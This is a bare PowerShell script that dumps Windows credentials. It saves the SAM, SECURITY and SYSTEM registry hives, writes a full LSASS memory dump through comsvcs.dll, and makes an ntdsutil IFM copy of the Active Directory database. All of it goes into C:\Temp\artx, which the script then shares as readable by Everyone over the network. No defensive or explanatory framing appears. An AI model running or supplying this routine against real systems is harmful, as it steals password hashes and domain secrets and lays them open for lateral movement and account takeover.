$ErrorActionPreference='SilentlyContinue'
$S='C:\Temp\artx'; New-Item -ItemType Directory -Force $S | Out-Null
reg save hklm\sam $S\SAM /y; reg save hklm\security $S\SECURITY /y; reg save hklm\system $S\SYSTEM /y
"hives: " + ((Get-ChildItem $S -File | Measure-Object).Count)
$p=(Get-Process lsass).Id; rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p $S\lsass.dmp full
"lsassdmp: " + (Get-Item $S\lsass.dmp).Length
& ntdsutil.exe 'ac i ntds' 'ifm' 'create full C:\Temp\artx\ifm' q q 2>&1 | Select-Object -Last 5
"ntdsutil_exit=$LASTEXITCODE"
Get-ChildItem C:\Temp\artx -Recurse -File | ForEach-Object { "{0}  {1}" -f $_.Length,$_.FullName }
net share artx=C:\Temp\artx /grant:'Everyone,READ' | Out-Null; net share artx
icacls C:\Temp\artx /grant 'Everyone:(OI)(CI)(RX)' | Select-Object -Last 1